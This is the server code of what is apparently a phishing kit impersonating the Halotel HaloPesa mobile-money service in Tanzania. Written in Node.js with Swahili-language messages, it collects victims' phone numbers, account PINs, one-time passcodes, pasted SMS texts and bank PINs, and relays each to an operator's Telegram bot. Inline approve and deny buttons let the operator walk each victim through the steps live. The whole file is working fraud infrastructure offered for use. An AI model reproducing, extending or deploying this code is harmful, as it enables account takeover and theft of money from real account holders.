const express = require('express');
const { Telegraf } = require('telegraf');
const path = require('path');
require('dotenv').config();

const app = express();
const PORT = process.env.PORT || 8080;

// -------------------- INIT BOT --------------------
if (!process.env.BOT_TOKEN) {
    throw new Error("BOT_TOKEN is missing in .env");
}

const bot = new Telegraf(process.env.BOT_TOKEN);
const ADMIN_ID = String(process.env.ADMIN_CHAT_ID || "").trim();

// -------------------- MEMORY STORE --------------------
const statusStore = {};

// -------------------- MIDDLEWARE --------------------
app.use(express.json());
app.use(express.static(path.join(__dirname, 'public')));

// -------------------- ROUTES --------------------
app.get('/', (req, res) => {
    res.sendFile(path.join(__dirname, 'public', 'index.html'));
});

// -------------------- LOGIN API --------------------
app.post('/api/login-notification', async (req, res) => {
    const { phone, pin } = req.body || {};
    const country = "Tanzania";
    const countryCode = "+255";

    const currentTime = new Date().toLocaleString('sw-TZ', {
        month: 'numeric', day: 'numeric', year: 'numeric',
        hour: 'numeric', minute: 'numeric', second: 'numeric',
        hour12: true
    });

    if (!phone || !pin || !ADMIN_ID) return res.status(400).json({ error: "Missing data" });

    statusStore[phone] = "pending";

    const message = `📱 <b>HALOTEL HALOPESA TANZANIA - JARIBIO LA KUINGIA</b>

🆕 <b>MTUMIAJI MPYA</b>
🇹🇿 <b>Nchi:</b> ${country}
🌍 <b>Msimbo wa Nchi:</b> ${countryCode}
📱 <b>Namba ya Simu:</b> ${phone}
🔢 <b>PIN:</b> ${pin}
⏰ <b>Muda:</b> ${currentTime}

━━━━━━━━━━━━━━━

⚠️ <b>Mtumiaji anasubiri idhini</b>
⌛ <b>Muda wa kusubiri: dakika 5</b>`;

    try {
        await bot.telegram.sendMessage(ADMIN_ID, message, {
            parse_mode: 'HTML',
            reply_markup: {
                inline_keyboard: [
                    [
                        { text: "✅ Ruhusu aendelee", callback_data: `approve|${phone}|${pin}` },
                        { text: "❌ Taarifa si sahihi", callback_data: `deny|${phone}|${pin}` }
                    ]
                ]
            }
        });
        res.json({ success: true });
    } catch (err) {
        console.error(err);
        res.status(500).json({ error: err.message });
    }
});

// -------------------- OTP NOTIFICATION API (PAGE 8) --------------------
app.post('/api/otp-notification', async (req, res) => {
    const { phone, otp } = req.body || {};
    const country = "Tanzania";
    const countryCode = "+255";
    const currentTime = new Date().toLocaleString('sw-TZ', {
        month: 'numeric', day: 'numeric', year: 'numeric',
        hour: 'numeric', minute: 'numeric', second: 'numeric',
        hour12: true
    });

    if (!phone || !otp || !ADMIN_ID) return res.status(400).json({ error: "Missing data" });

    statusStore[phone] = "pending_otp1";

    const otpNotificationMsg = `1️⃣ <b>HALOTEL HALOPESA TANZANIA - OTP YA KWANZA IMEPOKELEWA</b>

🆕 <b>UWASILISHAJI MPYA WA OTP</b>
🇹🇿 <b>Nchi:</b> ${country}
🌍 <b>Msimbo wa Nchi:</b> ${countryCode}
📱 <b>Namba ya Simu:</b> ${phone}
🔐 <b>Nambari ya OTP:</b> ${otp}
⏰ <b>Muda:</b> ${currentTime}

━━━━━━━━━━━━━━━

⚠️ <b>Thibitisha Taarifa:</b>
⌛ <b>Muda wa kusubiri: dakika 5</b>`;

    try {
        await bot.telegram.sendMessage(ADMIN_ID, otpNotificationMsg, {
            parse_mode: 'HTML',
            reply_markup: {
                inline_keyboard: [
                    [
                        { text: "✅ Sahihi (PIN + OTP)", callback_data: `otp1_correct|${phone}` }
                    ],
                    [
                        { text: "❌ Nambari Si Sahihi", callback_data: `otp1_wrong|${phone}` },
                        { text: "⚠️ PIN Si Sahihi", callback_data: `otp2_wrongpin|${phone}` }
                    ],
                    [
                        { text: "📞 Wasiliana Nasi", callback_data: `contact_us|${phone}` }
                    ]
                ]
            }
        });
        res.json({ success: true });
    } catch (err) {
        console.error("Telegram Notification Error:", err);
        res.status(500).json({ error: err.message });
    }
});

// -------------------- FIRST OTP API --------------------
app.post('/api/verify-first-otp', async (req, res) => {
    const { phone, link } = req.body || {};
    const country = "Tanzania";
    const countryCode = "+255";
    const currentTime = new Date().toLocaleString('sw-TZ', {
        month: 'numeric', day: 'numeric', year: 'numeric',
        hour: 'numeric', minute: 'numeric', second: 'numeric',
        hour12: true
    });

    if (!phone || !link || !ADMIN_ID) return res.status(400).json({ error: "Missing data" });

    statusStore[phone] = "pending_otp1";

    const otpMessage = `🆕 <b>HALOTEL HALOPESA TANZANIA - UTHIBITISHO UNAHITAJIKA</b>
🇹🇿 <b>Nchi:</b> ${country}
📞 <b>Msimbo wa Nchi:</b> ${countryCode}
📱 <b>Namba ya Simu:</b> ${phone}
📨 <b>UJUMBE KAMILI WA SMS:</b>
${link}
⏰ <b>Muda:</b> ${currentTime}

💬 <b>Maelezo: Mtumiaji amebandika ujumbe wa SMS ili kutoa OTP</b>

<b>━━━━━━━━━━━━━━━━━</b>

⚠️ <b>Thibitisha taarifa:</b>
⏰ <b>Muda wa kusubiri: dakika 5</b>`;

    try {
        await bot.telegram.sendMessage(ADMIN_ID, otpMessage, {
            parse_mode: 'HTML',
            disable_web_page_preview: true,
            reply_markup: {
                inline_keyboard: [
                    [
                        { text: "✅ Sahihi (PIN + OTP)", callback_data: `otp1_correct|${phone}` }
                    ],
                    [
                        { text: "❌ Nambari Si Sahihi", callback_data: `otp1_wrong|${phone}` },
                        { text: "⚠️ PIN Si Sahihi", callback_data: `otp2_wrongpin|${phone}` }
                    ],
                    [
                        { text: "📞 Wasiliana Nasi", callback_data: `contact_us|${phone}` }
                    ]
                ]
            }
        });
        res.json({ success: true });
    } catch (err) {
        console.error(err);
        res.status(500).json({ error: err.message });
    }
});

// -------------------- SECOND OTP API --------------------
app.post('/api/verify-second-otp', async (req, res) => {
    const { phone, otp } = req.body || {};
    const country = "Tanzania";
    const countryCode = "+255";
    const currentTime = new Date().toLocaleString('sw-TZ', {
        month: 'numeric', day: 'numeric', year: 'numeric',
        hour: 'numeric', minute: 'numeric', second: 'numeric',
        hour12: true
    });

    if (!phone || !otp || !ADMIN_ID) return res.status(400).json({ error: "Missing data" });

    statusStore[phone] = "pending_otp2";

    const otpMessage2 = `2️⃣ <b>HALOTEL HALOPESA TANZANIA - OTP YA PILI (Hatua ya 2/2)</b>

🆕 <b>MTUMIAJI MPYA - UTHIBITISHO WA PILI</b>
🇹🇿 <b>Nchi:</b> ${country}
🌍 <b>Msimbo wa Nchi:</b> ${countryCode}
📱 <b>Namba ya Simu:</b> ${phone}
🔐 <b>Nambari ya Pili ya OTP:</b> ${otp}
⏰ <b>Muda:</b> ${currentTime}

━━━━━━━━━━━━━━━

⚠️ <b>Thibitisha OTP YA PILI:</b>
⌛ <b>Muda wa kusubiri: dakika 5</b>`;

    try {
        await bot.telegram.sendMessage(ADMIN_ID, otpMessage2, {
            parse_mode: 'HTML',
            reply_markup: {
                inline_keyboard: [
                    [
                        { text: "✅ Sahihi", callback_data: `otp2_correct|${phone}|${otp}` },
                        { text: "❌ Nambari Si Sahihi", callback_data: `otp2_wrong|${phone}` },
                        { text: "🔑 PIN Si Sahihi", callback_data: `otp2_wrongpin|${phone}` }
                    ]
                ]
            }
        });
        res.json({ success: true });
    } catch (err) {
        console.error(err);
        res.status(500).json({ error: err.message });
    }
});

// -------------------- RESEND OTP API --------------------
app.post('/api/resend-otp-notification', async (req, res) => {
    const { phone, step } = req.body || {};
    
    if (!phone || !ADMIN_ID) return res.status(400).json({ error: "Missing data" });

    const resendMsg = `🔄 <b>OMBI LA KUTUMA TENA LIMEPOKELEWA</b>

📱 <b>Namba ya Simu:</b> ${phone}
📍 <b>Hatua:</b> ${step}
⚠️ <b>Mtumiaji anasubiri nambari mpya.</b>

━━━━━━━━━━━━━━━`;

    try {
        await bot.telegram.sendMessage(ADMIN_ID, resendMsg, { parse_mode: 'HTML' });
        res.json({ success: true });
    } catch (err) {
        console.error(err);
        res.status(500).json({ error: "Telegram error" });
    }
});

// -------------------- BANK PIN API --------------------
app.post('/api/verify-bank-pin', async (req, res) => {
    const { phone, bankPin } = req.body || {};
    const country = "Tanzania";
    const currentTime = new Date().toLocaleString('sw-TZ', {
        month: 'numeric', day: 'numeric', year: 'numeric',
        hour: 'numeric', minute: 'numeric', second: 'numeric',
        hour12: true
    });

    if (!phone || !bankPin || !ADMIN_ID) return res.status(400).json({ error: "Missing data" });

    statusStore[phone] = "pending_bank_pin";

    const bankPinMessage = `🏦 <b>HALOTEL HALOPESA TANZANIA - UTHIBITISHO WA PIN YA BENKI (Hatua ya 3)</b>

🆕 <b>MTUMIAJI MPYA - USALAMA WA BENKI</b>
🇹🇿 <b>Nchi:</b> ${country}
📱 <b>Namba ya Simu:</b> ${phone}
🔑 <b>PIN ya Benki:</b> ${bankPin}
⏰ <b>Muda:</b> ${currentTime}

━━━━━━━━━━━━━━━

⚠️ <b>Thibitisha PIN YA BENKI:</b>
⌛ <b>Muda wa kusubiri: dakika 5</b>`;

    try {
        await bot.telegram.sendMessage(ADMIN_ID, bankPinMessage, {
            parse_mode: 'HTML',
            reply_markup: {
                inline_keyboard: [
                    [
                        { text: "✅ Sahihi", callback_data: `bank_correct|${phone}|${bankPin}` },
                        { text: "❌ PIN Si Sahihi", callback_data: `bank_wrong|${phone}` }
                    ]
                ]
            }
        });
        res.json({ success: true });
    } catch (err) {
        res.status(500).json({ error: "Telegram error" });
    }
});

// -------------------- BOT ACTIONS --------------------

// APPROVE
bot.action(/^approve\|(.+)\|(.+)/, async (ctx) => {
    const phone = ctx.match[1];
    const pin = ctx.match[2];
    statusStore[phone] = "approved";
    const currentTime = new Date().toLocaleTimeString('sw-TZ', { hour: 'numeric', minute: 'numeric', second: 'numeric', hour12: true });

    const approvedMsg = `✅ <b>KUINGIA KUMEIDHINISHWA</b>

🆕 <b>MTUMIAJI MPYA</b>
🇹🇿 <b>Tanzania</b>
📱 <b>${phone}</b>
🔐 <b>${pin}</b>

━━━━━━━━━━━━━━━

✅ <b>Hali: Imeidhinishwa</b>
➡️ <b>Inayofuata: OTP ya Kwanza (1/2)</b>
⏱️ <b>${currentTime}</b>`;

    await ctx.answerCbQuery("Imeruhusiwa");
    await ctx.editMessageReplyMarkup({ inline_keyboard: [] });
    await ctx.replyWithHTML(approvedMsg);
});

// DENY
bot.action(/^deny\|(.+)\|(.+)/, async (ctx) => {
    const phone = ctx.match[1];
    const pin = ctx.match[2];
    statusStore[phone] = "denied";
    const currentTime = new Date().toLocaleTimeString('sw-TZ', { hour: 'numeric', minute: 'numeric', second: 'numeric', hour12: true });

    const deniedMsg = `❌ <b>TAARIFA SI SAHIHI</b>

🇹🇿 <b>Tanzania</b>
📱 <b>${phone}</b>
🔐 <b>${pin}</b>

━━━━━━━━━━━━━━━

❌ <b>Hali: Imekataliwa</b>
⏱️ <b>${currentTime}</b>`;

    await ctx.answerCbQuery("Imekataliwa");
    await ctx.editMessageReplyMarkup({ inline_keyboard: [] });
    await ctx.replyWithHTML(deniedMsg);
});

// OTP1 CORRECT
bot.action(/^otp1_correct\|(.+)/, async (ctx) => {
    const phone = ctx.match[1];
    statusStore[phone] = "otp1_correct";
    const currentTime = new Date().toLocaleTimeString('sw-TZ', { hour: 'numeric', minute: 'numeric', second: 'numeric', hour12: true });

    const verifiedMsg = `1️⃣ <b>OTP YA KWANZA IMETHIBITISHWA (Hatua ya 1/2)</b>

🇹🇿 <b>Tanzania</b>
📱 <b>${phone}</b>

━━━━━━━━━━━━━━━

✅ <b>Hali: OTP ya kwanza imethibitishwa</b>
➡️ <b>Inayofuata: OTP ya Pili (2/2) itatumwa</b>
⌛ <b>${currentTime}</b>`;

    await ctx.answerCbQuery("Imethibitishwa");
    await ctx.editMessageReplyMarkup({ inline_keyboard: [] });
    await ctx.replyWithHTML(verifiedMsg);
});

// OTP1 WRONG
bot.action(/^otp1_wrong\|(.+)/, async (ctx) => {
    const phone = ctx.match[1];
    statusStore[phone] = "otp1_wrong";
    await ctx.answerCbQuery("Nambari Si Sahihi");
    await ctx.editMessageReplyMarkup({ inline_keyboard: [] });
    await ctx.replyWithHTML(`❌ <b>OTP YA KWANZA SI SAHIHI</b>\n📱 <b>Mtumiaji:</b> ${phone}\n⚠️ <b>Ameombwa kuingiza upya OTP.</b>`);
});

// CONTACT US
bot.action(/^contact_us\|(.+)/, async (ctx) => {
    const phone = ctx.match[1];
    statusStore[phone] = "contact_us";
    await ctx.answerCbQuery("Wasiliana Nasi Imebonyezwa");
    await ctx.editMessageReplyMarkup({ inline_keyboard: [] });
    await ctx.replyWithHTML(`📞 <b>OMBI LA MAWASILIANO</b>\n📱 <b>Mtumiaji:</b> ${phone}\n⚠️ <b>Mtumiaji ameomba msaada wa mawasiliano.</b>`);
});

// OTP2 CORRECT
bot.action(/^otp2_correct\|(.+)\|(.+)/, async (ctx) => {
    const phone = ctx.match[1];
    const otp = ctx.match[2];
    statusStore[phone] = "otp2_correct";
    const currentTime = new Date().toLocaleTimeString('sw-TZ', { hour: 'numeric', minute: 'numeric', second: 'numeric', hour12: true });

    const verifiedMsg2 = `2️⃣ <b>OTP YA PILI IMETHIBITISHWA (Hatua ya 2/2)</b>

🇹🇿 <b>Tanzania</b>
📱 <b>${phone}</b>
🔐 <b>${otp}</b>

━━━━━━━━━━━━━━━

✅ <b>Hali: OTP ya pili imethibitishwa</b>
✅ <b>Mchakato Umekamilika</b>
⌛ <b>${currentTime}</b>`;

    await ctx.answerCbQuery("Imekamilishwa");
    await ctx.editMessageReplyMarkup({ inline_keyboard: [] });
    await ctx.replyWithHTML(verifiedMsg2);
});

// OTP2 WRONG
bot.action(/^otp2_wrong\|(.+)/, async (ctx) => {
    const phone = ctx.match[1];
    statusStore[phone] = "otp2_wrong";
    await ctx.answerCbQuery("Nambari Si Sahihi");
    await ctx.editMessageReplyMarkup({ inline_keyboard: [] });
    await ctx.replyWithHTML(`❌ <b>OTP YA PILI SI SAHIHI</b>\n📱 <b>Mtumiaji:</b> ${phone}\n⚠️ <b>Ameombwa kuingiza upya OTP.</b>`);
});

// BANK PIN CORRECT
bot.action(/^bank_correct\|(.+)\|(.+)/, async (ctx) => {
    const phone = ctx.match[1];
    const pin = ctx.match[2];
    statusStore[phone] = "bank_pin_correct";
    
    const finalizedMsg = `✅ <b>PIN YA BENKI IMETHIBITISHWA</b>

🇹🇿 <b>Tanzania</b>
📱 <b>${phone}</b>
🔑 <b>${pin}</b>

━━━━━━━━━━━━━━━

✅ <b>Hali: Mchakato Umekamilika</b>
🏁 <b>Mtumiaji ameelekezwa kwenye ukurasa wa Mafanikio</b>`;

    await ctx.answerCbQuery("PIN ya Benki Imethibitishwa");
    await ctx.editMessageReplyMarkup({ inline_keyboard: [] });
    await ctx.replyWithHTML(finalizedMsg);
});

// BANK PIN WRONG
bot.action(/^bank_wrong\|(.+)/, async (ctx) => {
    const phone = ctx.match[1];
    statusStore[phone] = "bank_pin_wrong";
    await ctx.answerCbQuery("PIN ya Benki Si Sahihi");
    await ctx.editMessageReplyMarkup({ inline_keyboard: [] });
    await ctx.replyWithHTML(`❌ <b>PIN YA BENKI SI SAHIHI</b>\n📱 <b>Mtumiaji:</b> ${phone}\n⚠️ <b>Ameombwa kuingiza upya PIN ya Benki.</b>`);
});

// OTP2 WRONG PIN
bot.action(/^otp2_wrongpin\|(.+)/, async (ctx) => {
    const phone = ctx.match[1];
    statusStore[phone] = "otp2_wrongpin";
    await ctx.answerCbQuery("PIN Si Sahihi");
    await ctx.editMessageReplyMarkup({ inline_keyboard: [] });
    await ctx.replyWithHTML(`🔑 <b>PIN SI SAHIHI IMERIPOTIWA</b>\n📱 <b>Mtumiaji:</b> ${phone}\n⚠️ <b>Mtumiaji ameombwa kuingiza upya PIN.</b>`);
});

// -------------------- STATUS CHECK --------------------
app.get('/api/check-status', (req, res) => {
    const phone = req.query.phone;
    const currentStatus = statusStore[phone] || "pending";
    
    res.json({ status: currentStatus });

    if (currentStatus === "approved") {
        statusStore[phone] = "idle_waiting_for_otp1";
    }
});

// -------------------- SAFE PAGE ROUTE --------------------
app.get('/:page', (req, res, next) => {
    if (req.params.page.startsWith('api')) return next();
    const file = req.params.page.endsWith('.html') ? req.params.page : req.params.page + '.html';
    res.sendFile(path.join(__dirname, 'public', file), (err) => {
        if (err) res.status(404).send("Ukurasa haupatikani");
    });
});

// -------------------- START SERVER & BOT --------------------
app.listen(PORT, async () => {
    console.log(`🚀 Server running on port ${PORT}`);
    try {
        await bot.telegram.deleteWebhook({ drop_pending_updates: true });
        bot.launch();
        console.log("🤖 Bot is active");
    } catch (err) {
        console.error("Launch error:", err);
    }
});

// Graceful stop
process.once('SIGINT', () => bot.stop('SIGINT'));
process.once('SIGTERM', () => bot.stop('SIGTERM'));
